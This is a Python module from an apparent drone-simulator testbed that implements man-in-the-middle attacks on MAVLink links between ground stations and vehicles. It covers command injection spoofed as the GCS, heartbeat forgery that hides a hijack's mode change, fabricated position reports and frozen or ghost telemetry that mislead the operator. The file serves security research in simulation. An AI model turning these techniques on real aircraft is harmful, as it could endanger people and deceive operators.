"""
Pluggable man-in-the-middle strategies.

A strategy decides what happens to each message the MITM intercepts on the two
primary directions of the GCS<->vehicle link:

- ``on_downlink``  — telemetry travelling Logic -> GCS
- ``on_uplink``    — commands travelling GCS -> Logic

Each hook returns the (possibly modified) message to forward it, or ``None`` to
drop it. Strategies may also *inject* their own messages via the
:class:`MITMContext` handed to :meth:`MITMStrategy.bind` at startup.

The default :class:`PassthroughStrategy` forwards everything unchanged. New
attacks subclass :class:`MITMStrategy`, take typed constructor kwargs, and
register with :meth:`MITMStrategy.register`; a notebook constructs one
directly (e.g. ``InterventionStrategy(Intervention(...))``) and assigns it to
``vehicle.mitm``. This mirrors ``Plan``/``PlanSpec``
(``simulator/planner/plan.py``): each strategy builds its own ``self._spec``
so :meth:`MITMStrategy.build` can reconstruct it from JSON on the far side of
the ``simulator.mitm`` subprocess boundary.

:class:`InterventionStrategy` is the "hijack" attack: it runs a real GCS
:class:`~simulator.entities.intervention.Intervention` (trigger + guided plan)
from the man-in-the-middle position, reusing the exact same
:class:`~simulator.runtime.gcs_intervention.InterventionRunner` the GCS drives —
only the injection point differs.
"""

from __future__ import annotations

import logging
import threading
from dataclasses import asdict, dataclass
from math import atan2, degrees, hypot
from typing import TYPE_CHECKING, Any, ClassVar, TypeAlias, TypeVar, cast

from pymavlink.dialects.v20 import ardupilotmega as mavlink

from simulator.helpers.connections.mavlink.streams import encode_position_target
from simulator.helpers.coordinates import ENU, GRA

if TYPE_CHECKING:
    from collections.abc import Callable, Mapping, Sequence

    from simulator.entities.intervention import Intervention, Trigger
    from simulator.entities.riddata import RIDData
    from simulator.helpers.connections import MAVConnection
    from simulator.runtime.gcs_intervention import InterventionRunner
    from simulator.runtime.mitm.rid_sniffer import RIDSniffer

MAVMsg: TypeAlias = mavlink.MAVLink_message
S = TypeVar("S", bound="MITMStrategy")


@dataclass(frozen=True)
class MITMSpec:
    """Specification for building a MITMStrategy, JSON-serializable."""

    strategy_class: str
    kwargs: dict[str, Any]

    def to_dict(self) -> dict[str, Any]:
        """Convert MITMSpec to a dictionary."""
        return asdict(self)


class MITMContext:
    """
    Handle that lets a strategy inject MAVLink into the proxied links.

    The MITM owns the two outbound connections; a strategy uses this context to
    originate messages (spoofing, command injection) rather than only
    transforming messages that happen to pass through.

    `gra_origin` is the run's geodetic origin, threaded in so a strategy that
    reuses the planner machinery (`InterventionStrategy`) can resolve its ENU
    waypoints exactly as the GCS does.

    `gcs_names` is index-aligned with `to_gcs` (and thus with `target_mask` /
    `target_indices` on `SpoofGCSStrategy`), so a strategy can log which GCS
    it acted on by name instead of by position.

    `port_offset` is the victim vehicle's per-UAV port offset, letting a
    strategy locate the victim's ZMQ feeds (e.g. its `ORC_RID` Remote ID
    stream, which `HijackPursuitStrategy` eavesdrops via `RIDSniffer`).

    `seeded` is True in a seeded run: the proxy is then stepped by the clock
    (`simulator.mitm._ClockedMITM`), so a strategy starts no thread and sends
    only from a hook, and keeps any timing on sim time (`on_step`'s `now_s`).
    """

    def __init__(
        self,
        sysid: int,
        to_logic: MAVConnection,
        to_gcs: Sequence[MAVConnection],
        gra_origin: GRA,
        gcs_names: Sequence[str] = (),
        port_offset: int = 0,
        seeded: bool = False,
    ) -> None:
        self.sysid = sysid
        self.gra_origin = gra_origin
        self.gcs_names = list(gcs_names)
        self.port_offset = port_offset
        self.seeded = seeded
        self._to_logic = to_logic
        self._to_gcs = to_gcs
        # srcSystem 255 -> injected commands look GCS-origin; srcSystem <sysid>
        # -> injected telemetry looks vehicle-origin.
        self._logic_encoder = mavlink.MAVLink(None, srcSystem=255, srcComponent=200)
        self._gcs_encoder = mavlink.MAVLink(None, srcSystem=sysid, srcComponent=200)
        self._lock = threading.Lock()

    @property
    def command_conn(self) -> MAVConnection:
        """
        The Logic-facing command connection (spoofed as the GCS, srcSystem 255).

        A strategy that drives a full guided plan (`InterventionStrategy`) hands
        this to an `InterventionRunner` so its `MAVLinkManager` sends land at
        Logic just as the GCS's command channel would.
        """
        return self._to_logic

    def inject_to_logic(self, msg: MAVMsg) -> None:
        """Send an attacker-originated message toward the vehicle's Logic."""
        with self._lock:
            self._to_logic.write(msg.pack(self._logic_encoder))

    def inject_to_gcs(self, msg: MAVMsg, indices: Sequence[int]) -> None:
        """Send an attacker-originated message toward the GCS(s) at `indices`."""
        with self._lock:
            packed = msg.pack(self._gcs_encoder)
            for i in indices:
                self._to_gcs[i].write(packed)

    def gcs_labels(self, indices: Sequence[int]) -> list[str]:
        """Resolve GCS `indices` to their names, for logging (falls back to `#i`)."""
        return [
            self.gcs_names[i] if i < len(self.gcs_names) else f"#{i}" for i in indices
        ]


class MITMStrategy:
    """Base strategy: transparent passthrough in both directions."""

    _REGISTRY: ClassVar[dict[str, type[MITMStrategy]]] = {}

    def __init__(self) -> None:
        self.ctx: MITMContext | None = None
        self._spec: MITMSpec | None = None

    def bind(self, ctx: MITMContext) -> None:
        """Receive the injection context once, before relays start."""
        self.ctx = ctx

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Handle a telemetry message travelling Logic -> GCS."""
        return msg

    def on_uplink(self, msg: MAVMsg) -> MAVMsg | None:
        """Handle a command message travelling GCS -> Logic."""
        return msg

    # Seeded runs only: the proxy calls these instead of the strategy running
    # its own threads. Defaults do nothing (most strategies only hook messages).

    def wait_sync(self, stopping: Callable[[], bool]) -> bool:
        """Before the clock: wait for the strategy's own feeds; False if stopped."""
        return True

    def drain(self, prev_act_us: int | None) -> None:
        """Read the strategy's own inputs sent up to the step at `prev_act_us`."""

    def on_step(self, now_s: float) -> None:
        """End of each ACT, after relaying: act on sim time `now_s`."""

    def close(self) -> None:
        """Release any resources the strategy started (default: nothing)."""

    def get_spec(self) -> MITMSpec:
        """Get the specification of this strategy."""
        if self._spec is None:
            raise RuntimeError(f"{type(self).__name__} does not expose a specification")
        return self._spec

    @classmethod
    def register(cls, name: str) -> Callable[[type[S]], type[S]]:
        """Register a MITMStrategy subclass under `name`."""

        def decorator(strategy_cls: type[S]) -> type[S]:
            cls._REGISTRY[name] = strategy_cls
            return strategy_cls

        return decorator

    @classmethod
    def build(cls, spec: MITMSpec) -> MITMStrategy:
        """Build a MITMStrategy from its specification (default: passthrough)."""
        strategy_cls = cls._REGISTRY.get(spec.strategy_class)
        if strategy_cls is None:
            logging.warning(
                "Unknown MITM strategy %r; falling back to passthrough",
                spec.strategy_class,
            )
            strategy_cls = PassthroughStrategy
        return strategy_cls(**spec.kwargs)


class StealthModeMask:
    """
    Hides an attacker-induced flight-mode change from the GCS.

    The giveaway of a man-in-the-middle hijack is the vehicle's ``HEARTBEAT``
    reporting a new ``custom_mode`` (e.g. ArduCopter AUTO ``3`` -> GUIDED ``4``)
    once the attacker switches it to GUIDED. Dropping ``HEARTBEAT`` outright
    would stall the GCS (it blocks on ``wait_heartbeat`` and treats the link as
    dead), so instead this mask *rewrites* the mode fields on downlink heartbeats
    back to the last mode the vehicle reported before the hijack fired.

    A second, firmware-dependent tell is the ``STATUSTEXT`` some autopilots emit
    on a mode change (ArduPlane and some copter configs announce the new mode by
    name, e.g. ``"GUIDED"``). ArduCopter SITL in the default config does not emit
    one — the heartbeat mask alone hides the switch there — but to stay airtight
    across firmwares the mask also *drops* any downlink ``STATUSTEXT`` that names
    the hijack mode once engaged (``hijack_mode_name``).

    Conceptually this is the downlink analogue of the uplink
    :data:`~simulator.runtime.vehicle.gcs_cmd_forwarder.GCS_FORWARD_TYPES`
    allowlist: rather than selecting which message *types* pass, it scrubs the
    fields (and drops the texts) within always-forwarded types that would betray
    the attack.

    Usage: feed every downlink message to :meth:`observe` while inactive to keep
    the cover mode current, call :meth:`engage` the moment the hijack fires, and
    route every subsequent downlink message through :meth:`mask` thereafter
    (which returns ``None`` for a message that must be dropped). Engagement is a
    one-way latch — once masking, it freezes the pre-hijack cover mode for good,
    which stays correct even if the attacker later releases control (the real
    mode returns to the cover mode and heartbeats then pass through unchanged).
    """

    def __init__(self, hijack_mode_name: str | None = None) -> None:
        # Encoder used to re-pack the rewritten heartbeat. srcSystem is set from
        # the observed heartbeat so the forged beacon keeps the vehicle's id.
        self._encoder = mavlink.MAVLink(None, srcComponent=200)
        # Uppercased name of the mode the attacker switches into; any STATUSTEXT
        # mentioning it is a mode-change announcement that would leak the hijack.
        self._hijack_mode_name = hijack_mode_name.upper() if hijack_mode_name else None
        self._active = False
        self._cover_base_mode: int | None = None
        self._cover_custom_mode: int | None = None

    def observe(self, msg: MAVMsg) -> None:
        """Record the latest pre-hijack mode from a benign heartbeat."""
        if self._active or msg.get_type() != "HEARTBEAT":
            return
        heartbeat = cast("mavlink.MAVLink_heartbeat_message", msg)
        self._cover_base_mode = int(heartbeat.base_mode)
        self._cover_custom_mode = int(heartbeat.custom_mode)

    def engage(self) -> None:
        """Freeze the current cover mode and start masking subsequent heartbeats."""
        self._active = True
        logging.info(
            "MITM stealth: masking flight mode as base=%s custom=%s",
            self._cover_base_mode,
            self._cover_custom_mode,
        )

    @property
    def active(self) -> bool:
        """Whether the mask is currently rewriting downlink messages."""
        return self._active

    def mask(self, msg: MAVMsg) -> MAVMsg | None:
        """
        Scrub a downlink message so it cannot betray the hijack.

        Returns the (possibly rewritten) message to forward it, or ``None`` to
        drop it. While inactive, every message passes untouched. Once engaged:

        - a ``HEARTBEAT`` whose mode diverges from the cover mode is re-encoded
          with the frozen cover mode (one matching the cover mode passes as-is);
        - a ``STATUSTEXT`` that names the hijack mode is dropped;
        - every other message passes untouched.
        """
        if not self._active:
            return msg
        msg_type = msg.get_type()
        if msg_type == "STATUSTEXT":
            return None if self._names_hijack_mode(msg) else msg
        if msg_type != "HEARTBEAT":
            return msg
        heartbeat = cast("mavlink.MAVLink_heartbeat_message", msg)
        if (
            self._cover_custom_mode is None
            or self._cover_base_mode is None
            or (
                heartbeat.custom_mode == self._cover_custom_mode
                and heartbeat.base_mode == self._cover_base_mode
            )
        ):
            return msg
        self._encoder.srcSystem = heartbeat.get_srcSystem()
        forged = self._encoder.heartbeat_encode(
            heartbeat.type,
            heartbeat.autopilot,
            self._cover_base_mode,
            self._cover_custom_mode,
            heartbeat.system_status,
            heartbeat.mavlink_version,
        )
        # `heartbeat_encode` returns an unpacked message (empty `_msgbuf`), so the
        # relay re-packs it from the rewritten fields; no buffer to clear here.
        return forged

    def _names_hijack_mode(self, msg: MAVMsg) -> bool:
        """Return True if a STATUSTEXT names the hijack mode (and must be dropped)."""
        if self._hijack_mode_name is None:
            return False
        statustext = cast("mavlink.MAVLink_statustext_message", msg)
        if self._hijack_mode_name not in str(statustext.text).upper():
            return False
        logging.info(
            "MITM stealth: dropping mode-change STATUSTEXT %r", statustext.text
        )
        return True


@MITMStrategy.register("passthrough")
class PassthroughStrategy(MITMStrategy):
    """Forward every message unmodified (default)."""

    def __init__(self) -> None:
        super().__init__()
        self._spec = MITMSpec(strategy_class="passthrough", kwargs={})


@MITMStrategy.register("blackout")
class BlackoutStrategy(MITMStrategy):
    """
    Blind the GCS: drop all commands and all telemetry.

    To avoid deadlocking the simulation, the attacker keeps the link *looking*
    alive: ``HEARTBEAT`` (the GCS blocks on ``wait_heartbeat`` at startup) and
    the ``LOGIC_DONE``/``LOGIC_FAILED`` completion signal are still forwarded.
    Everything else — position, mission state, attitude, and all GCS commands —
    is suppressed.
    """

    #: Downlink message types always forwarded so the sim can run/terminate.
    _ALLOW_DOWNLINK: frozenset[str] = frozenset({"HEARTBEAT", "STATUSTEXT"})

    def __init__(self) -> None:
        super().__init__()
        self._spec = MITMSpec(strategy_class="blackout", kwargs={})

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Drop all telemetry except the keep-alive heartbeat and completion signal."""
        msg_type = msg.get_type()
        if msg_type == "HEARTBEAT":
            return msg
        # Let the completion handshake through; drop other statustext.
        if msg_type == "STATUSTEXT" and getattr(msg, "text", "") in (
            "LOGIC_DONE",
            "LOGIC_FAILED",
        ):
            return msg
        return None

    def on_uplink(self, msg: MAVMsg) -> MAVMsg | None:
        """Drop every command; the GCS cannot reach the vehicle."""
        return None


@MITMStrategy.register("intervention")
class InterventionStrategy(MITMStrategy):
    """
    Run a GCS `Intervention` from the man-in-the-middle position (the hijack).

    Takes the very same object a GCS would — a `Trigger` plus a guided
    `InterventionPlan` — and drives it with the very same
    `InterventionRunner`; only the injection point differs. Relayed downlink
    telemetry is fed to the runner and it is ticked on every message, so the
    plan's waypoint margins and the trigger's `dwell` / `final` / proximity
    conditions all behave exactly as they do on the GCS side. Commands the
    runner emits are spoofed as the GCS (srcSystem 255) via the MITM's
    Logic-facing command connection.

    With a `MissionTrigger` this is the classic visible hijack: take control at
    a mission point and keep it, telemetry still flowing to the real GCS. With a
    `ProximityTrigger` the attacker hands control back when the condition
    clears, just like the GCS runner.

    Same target assumptions as a GCS intervention (`Intervention`): only a
    seq-based `MissionTrigger` needs the victim on an `AutoPlan`. Nothing
    enforces it.

    With ``stealth=True`` the hijack is hidden from the GCS: once the runner
    takes control (switching the victim into GUIDED), a
    :class:`StealthModeMask` rewrites downlink heartbeats back to the
    pre-hijack mode and drops any GUIDED mode-change ``STATUSTEXT``, so the GCS
    keeps seeing the mission mode while the attacker flies the vehicle.
    """

    _GUIDED_MODE_NAME = "GUIDED"  # name scrubbed from mode-change STATUSTEXTs

    def __init__(
        self,
        intervention: Intervention | Mapping[str, Any],
        stealth: bool = False,
    ) -> None:
        super().__init__()
        # Local import: keeps the planner chain out of every MITM process.
        from simulator.entities.intervention import Intervention as _Intervention

        iv_dict = (
            intervention.to_dict()
            if isinstance(intervention, _Intervention)
            else dict(intervention)
        )
        # Rebuild now so a malformed intervention fails fast in the notebook.
        self._intervention = _Intervention.from_dict(iv_dict)
        self._runner: InterventionRunner | None = None
        self.stealth = stealth
        self._mode_mask = StealthModeMask(hijack_mode_name=self._GUIDED_MODE_NAME)
        self._spec = MITMSpec(
            strategy_class="intervention",
            kwargs={"intervention": iv_dict, "stealth": stealth},
        )

    def bind(self, ctx: MITMContext) -> None:
        """
        Build the `InterventionRunner` against the Logic-facing command link.

        Seeded: built at the first downlink message instead. The runner sends a
        stream request as it is built, and before the clock starts Logic may not
        be listening yet; inside a step it is, so the request always arrives.
        """
        super().bind(ctx)
        if not ctx.seeded:
            self._runner = self._make_runner(ctx)

    def _make_runner(self, ctx: MITMContext) -> InterventionRunner:
        from simulator.config import DATA_PATH
        from simulator.helpers.logging.data_logger import DataLogger
        from simulator.runtime.gcs_intervention import InterventionRunner

        return InterventionRunner(
            sysid=ctx.sysid,
            intervention=self._intervention,
            cmd_conn=ctx.command_conn,
            gra_origin=ctx.gra_origin,
            data_logger=DataLogger(path=DATA_PATH / "mitm_cmd", sysid=ctx.sysid),
            source="MITM",
        )

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Feed telemetry to the intervention runner and advance it one tick."""
        if self._runner is None and self.ctx is not None and self.ctx.seeded:
            self._runner = self._make_runner(self.ctx)
        runner = self._runner
        if not self.stealth:
            if runner is not None:
                runner.feed(msg)
                runner.tick()
            return msg  # visible hijack: telemetry still flows to the GCS
        # Stealth: keep the cover mode current until the runner takes over, then
        # engage the mask so the GUIDED switch never reaches the GCS.
        if not self._mode_mask.active:
            self._mode_mask.observe(msg)
        if runner is not None:
            runner.feed(msg)
            runner.tick()
            if runner.engaged and not self._mode_mask.active:
                self._mode_mask.engage()
        return self._mode_mask.mask(msg)


@MITMStrategy.register("hijack_pursuit")
class HijackPursuitStrategy(MITMStrategy):
    """
    Attacker-driven pursuit: steer the victim to chase another vehicle.

    Mirrors :class:`~simulator.planner.plans.pursuit.PursuitPlan`, but the guided
    setpoints originate from the man-in-the-middle rather than a cooperative
    plan. On trigger the attacker switches the victim to GUIDED and then, in a
    background loop, streams ``SET_POSITION_TARGET_GLOBAL_INT`` toward the
    target's most recently overheard Remote ID position. The attacker learns the
    target's position passively via a
    :class:`~simulator.runtime.mitm.rid_sniffer.RIDSniffer` — it overhears the
    same Remote ID feed the victim's own logic receives, so the Oracle needs no
    changes.

    Takes typed kwargs: ``target_sysid`` (vehicle to pursue), ``trigger_seq``
    (default 1; fires once ``MISSION_CURRENT.seq >= trigger_seq``),
    ``update_interval`` (seconds between setpoints, default 1.0), and
    ``stealth`` (default ``False``; when ``True`` a :class:`StealthModeMask`
    hides the GUIDED-mode switch from the GCS).

    Note: the target's Remote ID only reaches the victim's feed while the two are
    within the Oracle's transmission range — the same constraint the cooperative
    pursuit lives under.
    """

    _GUIDED_CUSTOM_MODE = 4  # ArduCopter GUIDED
    _GUIDED_MODE_NAME = "GUIDED"  # name scrubbed from mode-change STATUSTEXTs

    def __init__(
        self,
        target_sysid: int,
        trigger_seq: int = 1,
        update_interval: float = 1.0,
        stealth: bool = False,
    ) -> None:
        super().__init__()
        self.target_sysid = target_sysid
        self.trigger_seq = trigger_seq
        self.update_interval = update_interval
        self.stealth = stealth
        self._fired = False
        self._mode_mask = StealthModeMask(hijack_mode_name=self._GUIDED_MODE_NAME)
        self._stop = threading.Event()
        self._sniffer: RIDSniffer | None = None
        self._pursue_thread: threading.Thread | None = None
        # Seeded runs only: pursuit runs from `on_step` on sim time.
        self._pursuing = False
        self._last_update_s: float | None = None
        # Builder used only to construct message objects (packed by the context).
        self._builder = mavlink.MAVLink(None, srcSystem=255, srcComponent=200)
        self._spec = MITMSpec(
            strategy_class="hijack_pursuit",
            kwargs={
                "target_sysid": target_sysid,
                "trigger_seq": trigger_seq,
                "update_interval": update_interval,
                "stealth": stealth,
            },
        )

    def bind(self, ctx: MITMContext) -> None:
        """
        Attach a RID sniffer to the victim's feed and start overhearing.

        Seeded: the sniffer is read once per clock step (`drain`) instead.
        """
        super().bind(ctx)
        from simulator.runtime.mitm.rid_sniffer import RIDSniffer as _RIDSniffer

        self._sniffer = _RIDSniffer(ctx.port_offset)
        if ctx.seeded:
            self._sniffer.clocked()
        else:
            self._sniffer.start()

    def wait_sync(self, stopping: Callable[[], bool]) -> bool:
        """Seeded: wait until the Oracle's Remote ID feed reaches the sniffer."""
        if self._sniffer is None:
            return True
        return self._sniffer.wait_sync(stopping)

    def drain(self, prev_act_us: int | None) -> None:
        """Seeded: take the Remote ID the Oracle sent in its last ACT."""
        if self._sniffer is not None:
            self._sniffer.drain(prev_act_us)

    def on_step(self, now_s: float) -> None:
        """Seeded: once pursuing, steer toward the target every `update_interval`."""
        if not self._pursuing:
            return
        last = self._last_update_s
        if last is not None and now_s - last < self.update_interval:
            return
        self._last_update_s = now_s
        self._pursue_once()

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Begin pursuit once the trigger seq is reached; keep telemetry flowing."""
        if not self._fired:
            if self.stealth:
                self._mode_mask.observe(msg)
            if msg.get_type() == "MISSION_CURRENT":
                mission_current = cast("mavlink.MAVLink_mission_current_message", msg)
                if mission_current.seq >= self.trigger_seq:
                    self._begin_pursuit()
                    self._fired = True
                    if self.stealth:
                        self._mode_mask.engage()
        # Telemetry still flows to the GCS; under stealth the GUIDED-mode switch
        # is scrubbed from heartbeats so the hijack is not betrayed.
        return self._mode_mask.mask(msg) if self.stealth else msg

    def _begin_pursuit(self) -> None:
        if self.ctx is None:
            logging.error("HijackPursuitStrategy not bound; cannot inject")
            return
        logging.info(
            "MITM hijack-pursuit: vehicle %s -> pursuing sysid %s",
            self.ctx.sysid,
            self.target_sysid,
        )
        set_mode = self._builder.set_mode_encode(
            self.ctx.sysid,
            mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
            self._GUIDED_CUSTOM_MODE,
        )
        self.ctx.inject_to_logic(set_mode)
        if self.ctx.seeded:
            self._pursuing = True  # `on_step` sends the first setpoint this ACT
            return
        self._pursue_thread = threading.Thread(target=self._pursue_loop, daemon=True)
        self._pursue_thread.start()

    def _pursue_loop(self) -> None:
        while not self._stop.is_set():
            self._pursue_once()
            self._stop.wait(self.update_interval)

    def _pursue_once(self) -> None:
        if self._sniffer is not None:
            rid = self._sniffer.latest(self.target_sysid)
            if rid is not None:
                self._inject_target(rid)
            else:
                logging.debug(
                    "MITM hijack-pursuit: no RID yet for sysid %s",
                    self.target_sysid,
                )

    def _inject_target(self, rid: RIDData) -> None:
        if self.ctx is None:
            return
        logging.info(
            "MITM hijack-pursuit: redirecting vehicle %s to target %s at "
            "(%.7f, %.7f, %.1f)",
            self.ctx.sysid,
            self.target_sysid,
            rid.gra_pos.lat,
            rid.gra_pos.lon,
            rid.gra_pos.alt,
        )
        setpoint = encode_position_target(
            self._builder,
            self.ctx.sysid,  # target_system
            1,  # target_component (autopilot)
            rid.gra_pos,
        )
        self.ctx.inject_to_logic(setpoint)

    def close(self) -> None:
        """Stop the pursuit loop and release the RID sniffer."""
        self._stop.set()
        if self._pursue_thread is not None:
            self._pursue_thread.join(timeout=1.0)
        if self._sniffer is not None:
            self._sniffer.stop()


#: Generous bound on distinguishable GCS-per-vehicle count for `target_mask`.
_SPOOF_MAX_GCS = 32


@MITMStrategy.register("spoof_gcs")
class SpoofGCSStrategy(MITMStrategy):
    """
    Inject a fabricated GLOBAL_POSITION_INT toward a chosen subset of GCS.

    Watches ``MISSION_CURRENT`` on the relayed telemetry; once
    ``seq >= trigger_seq``, injects one fake position report — spoofed to look
    like it came from the vehicle itself — toward the GCS connections selected
    by ``target_mask`` (bit *i* selects the GCS at position *i* in the
    vehicle's GCS list; bit 0 is the owner). Real telemetry keeps flowing
    unmodified to every GCS, so a targeted GCS sees the fabricated report
    interleaved with the genuine stream rather than in place of it — the
    downlink relay fans the same message out to all GCS, so a strategy can't
    suppress it for only some of them.
    """

    def __init__(
        self,
        trigger_seq: int = 1,
        target_mask: int = 0,
        spoof_lat: float = 0.0,
        spoof_lon: float = 0.0,
        spoof_alt: float = 0.0,
    ) -> None:
        super().__init__()
        self.trigger_seq = trigger_seq
        self.target_indices = [
            i for i in range(_SPOOF_MAX_GCS) if target_mask & (1 << i)
        ]
        self.spoof_lat = spoof_lat
        self.spoof_lon = spoof_lon
        self.spoof_alt = spoof_alt
        self._fired = False
        # Builder used only to construct message objects (packed by the context).
        self._builder = mavlink.MAVLink(None, srcSystem=255, srcComponent=200)
        self._spec = MITMSpec(
            strategy_class="spoof_gcs",
            kwargs={
                "trigger_seq": trigger_seq,
                "target_mask": target_mask,
                "spoof_lat": spoof_lat,
                "spoof_lon": spoof_lon,
                "spoof_alt": spoof_alt,
            },
        )

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Fire the spoofed position injection once the trigger seq is reached."""
        if (
            not self._fired
            and self.target_indices
            and msg.get_type() == "MISSION_CURRENT"
        ):
            mission_current = cast("mavlink.MAVLink_mission_current_message", msg)
            if mission_current.seq >= self.trigger_seq:
                self._inject_spoofed_position()
                self._fired = True
        return msg  # real telemetry still reaches every GCS

    def _inject_spoofed_position(self) -> None:
        if self.ctx is None:
            logging.error("SpoofGCSStrategy not bound to a MITMContext; cannot inject")
            return
        logging.info(
            "MITM spoof: reporting fake position (%.7f, %.7f, %.1f) to GCS %s",
            self.spoof_lat,
            self.spoof_lon,
            self.spoof_alt,
            self.ctx.gcs_labels(self.target_indices),
        )
        fake_position = self._builder.global_position_int_encode(
            0,  # time_boot_ms
            int(self.spoof_lat * 1e7),
            int(self.spoof_lon * 1e7),
            int(self.spoof_alt * 1000),
            int(self.spoof_alt * 1000),  # relative_alt: no home reference here
            0,  # vx
            0,  # vy
            0,  # vz
            0xFFFF,  # hdg: unknown
        )
        self.ctx.inject_to_gcs(fake_position, self.target_indices)


@MITMStrategy.register("spoof_owner_gcs")
class SpoofOwnerGCSStrategy(SpoofGCSStrategy):
    """
    `SpoofGCSStrategy` that always targets only the owner GCS (index 0).

    Same as `SpoofGCSStrategy` minus `target_mask`, which isn't exposed here.
    """

    def __init__(
        self,
        trigger_seq: int = 1,
        spoof_lat: float = 0.0,
        spoof_lon: float = 0.0,
        spoof_alt: float = 0.0,
    ) -> None:
        super().__init__(
            trigger_seq=trigger_seq,
            target_mask=1,  # bit 0 = owner
            spoof_lat=spoof_lat,
            spoof_lon=spoof_lon,
            spoof_alt=spoof_alt,
        )
        self._spec = MITMSpec(
            strategy_class="spoof_owner_gcs",
            kwargs={
                "trigger_seq": trigger_seq,
                "spoof_lat": spoof_lat,
                "spoof_lon": spoof_lon,
                "spoof_alt": spoof_alt,
            },
        )


@MITMStrategy.register("cloak_position")
class CloakPositionStrategy(MITMStrategy):
    """
    Let the drone's real position through until a `Trigger` fires, then freeze
    the GCS's view of it right there, `altitude_offset` metres higher.

    Reuses the exact same `Trigger` a GCS `Intervention` would use (typically
    a `ProximityTrigger` around the same point, with a wider `radius` so this
    fires first) rather than reimplementing its distance/timing logic, so the
    MITM's notion of "near" always matches the real guard's exactly. While the
    trigger doesn't hold, telemetry passes through unmodified, so the attack
    is undetectable from the trajectory alone until it matters. The instant it
    first holds, every subsequent `GLOBAL_POSITION_INT` downlink is replaced
    with the report the vehicle sent at that triggering instant, lat/lon
    unchanged but altitude raised by `altitude_offset` — so it also reads as
    "cleared the obstacle by climbing," not just "stopped moving." From the
    GCS's point of view the drone approaches and then holds a few metres
    higher, forever; a real `ProximityTrigger` driven by that frozen position
    never crosses its own `radius` (horizontal-only, so the altitude offset
    doesn't affect it either way) and so never engages. The vehicle itself is
    untouched — Logic reads its own SITL connection directly, so the real
    AUTO mission flies on into the obstacle regardless.

    Only `Trigger.holds()` is used, not the reversible engage/release
    semantics some triggers have (`TriggerContext.engaged` is always `False`)
    — this strategy only ever asks "has it fired yet," once and for good.
    """

    def __init__(
        self,
        trigger: Trigger | Mapping[str, Any],
        altitude_offset: float = 3.0,
    ) -> None:
        super().__init__()
        # Local import: keeps the planner chain out of every MITM process.
        from simulator.entities.intervention import Trigger as _Trigger

        self.trigger = (
            trigger if isinstance(trigger, _Trigger) else _Trigger.build(dict(trigger))
        )
        self.altitude_offset = altitude_offset
        self._gra_origin: GRA | None = None
        self._frozen: MAVMsg | None = None
        # Builder used only to construct the offset message (packed by the relay).
        self._builder = mavlink.MAVLink(None, srcSystem=255, srcComponent=200)
        self._spec = MITMSpec(
            strategy_class="cloak_position",
            kwargs={
                "trigger": self.trigger.to_dict(),
                "altitude_offset": altitude_offset,
            },
        )

    def bind(self, ctx: MITMContext) -> None:
        """Capture the run's geodetic origin, needed to resolve the real position."""
        super().bind(ctx)
        self._gra_origin = ctx.gra_origin

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Pass real telemetry through until triggered, then replay the frozen fix."""
        if msg.get_type() != "GLOBAL_POSITION_INT":
            return msg
        if self._frozen is not None:
            return self._frozen
        position = cast("mavlink.MAVLink_global_position_int_message", msg)
        if self._gra_origin is None or not self._trigger_holds(position):
            return msg
        self._frozen = self._raise_altitude(position)
        logging.info(
            "MITM cloak: trigger fired - freezing the GCS's view %.1fm above "
            "the real position here",
            self.altitude_offset,
        )
        return self._frozen

    def _trigger_holds(
        self, position: mavlink.MAVLink_global_position_int_message
    ) -> bool:
        from simulator.entities.intervention import TriggerContext

        assert self._gra_origin is not None
        pos_enu = self._gra_origin.to_rel(
            GRA.from_global_int(position.lat, position.lon, position.alt)
        )
        return self.trigger.holds(TriggerContext(position=pos_enu))

    def _raise_altitude(
        self, position: mavlink.MAVLink_global_position_int_message
    ) -> MAVMsg:
        offset_mm = int(self.altitude_offset * 1000)
        return self._builder.global_position_int_encode(
            position.time_boot_ms,
            position.lat,
            position.lon,
            position.alt + offset_mm,
            position.relative_alt + offset_mm,
            position.vx,
            position.vy,
            position.vz,
            position.hdg,
        )


@MITMStrategy.register("ghost_mission")
class GhostMissionStrategy(InterventionStrategy):
    """
    Hijack the vehicle while feeding the GCS a fabricated "mission continues" track.

    A step past the stealth hijack (:class:`InterventionStrategy` with
    ``stealth=True``): that one hides the *mode* change so the GCS keeps seeing
    AUTO, but the real position still flows through — so the map shows the drone
    veering off. This strategy additionally *rewrites* the downlink position, so
    the GCS's map shows the drone calmly flying its original planned route while
    the real vehicle is driven elsewhere by the hijack. It is the drone-downlink
    form of a false-data-injection / "ghost telemetry" attack: show the operator
    a normal picture while the physical process is subverted.

    It reuses the parent's hijack + :class:`StealthModeMask` wholesale and adds
    one thing: once the hijack engages, every ``GLOBAL_POSITION_INT`` on the
    downlink is replaced with a fake fix dead-reckoned along the planned route.
    Up to that instant the real position is still on-plan, so it passes through
    untouched and the fabrication is seamless.

    **Naive by design** — this is a proof of concept, not an airtight forgery:

    - The fake fix marches in a straight line from the hijack point to the
      *final* planned waypoint at ``navigation_speed``, then holds there. For a
      roughly straight mission that matches the plan; a bent route would be
      cut-cornered.
    - Only position is faked. ``MISSION_CURRENT`` seq, ``NAV_CONTROLLER_OUTPUT``
      and ``VFR_HUD`` still carry the truth, so a cross-check beyond the map
      would expose it. Altitude is held at the real cruise value (level route).

    ``route`` is the mission's ENU points (the same list the vehicle flies),
    relative to the run origin; ``navigation_speed`` is the cruise speed in m/s.
    """

    def __init__(
        self,
        intervention: Intervention | Mapping[str, Any],
        route: Sequence[ENU],
        navigation_speed: float = 5.0,
    ) -> None:
        super().__init__(intervention, stealth=True)
        # Rebuilt as `ENU`: a notebook passes `ENU`s directly, while on the far
        # side of the MITM subprocess boundary `route` arrives as serialized
        # `[x, y, z]` lists — this normalizes both so `_ghost_fix` can use `.x`/`.y`.
        self._route = [ENU(wp[0], wp[1], wp[2]) for wp in route]
        self._speed = navigation_speed
        # Fabrication state, anchored the instant the hijack engages.
        self._anchor: ENU | None = None
        self._t0_ms: int = 0
        self._alt_mm: int = 0
        self._relative_alt_mm: int = 0
        # Builder only constructs the fake message; the relay re-packs it with
        # the vehicle's sysid, so the forged fix reads as vehicle-origin.
